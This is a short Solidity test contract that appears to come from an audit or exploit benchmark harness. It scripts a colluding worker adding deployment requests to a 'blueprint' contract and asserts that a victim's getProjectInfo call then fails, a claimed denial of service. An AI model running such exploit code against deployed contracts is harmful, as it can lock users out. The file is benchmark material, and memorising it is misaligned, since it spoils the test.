// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_worker_collusion", 1);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        _victim(victim);
        _attacker(worker);

        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url);

        bytes memory data = abi.encodeWithSignature("getProjectInfo(bytes32)", projectId);
        vm.prank(victim);
        bool okBefore = _probe("getProjectInfo", address(blueprint), data);
        assertTrue(okBefore, "before probe failed");

        // Colluding worker completes the deployment; completed entries should be pruned if the claim holds.
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");

        // Attempt to add another deployment request to the same project.
        vm.prank(worker);
        try blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url) returns (bytes32) {
            // If this succeeds, deploymentIdList grows.
        } catch {}

        vm.prank(victim);
        bool okAfter = _probe("getProjectInfo", address(blueprint), data);
        assertFalse(okAfter, "DoS not demonstrated: getProjectInfo still succeeds");
    }
}
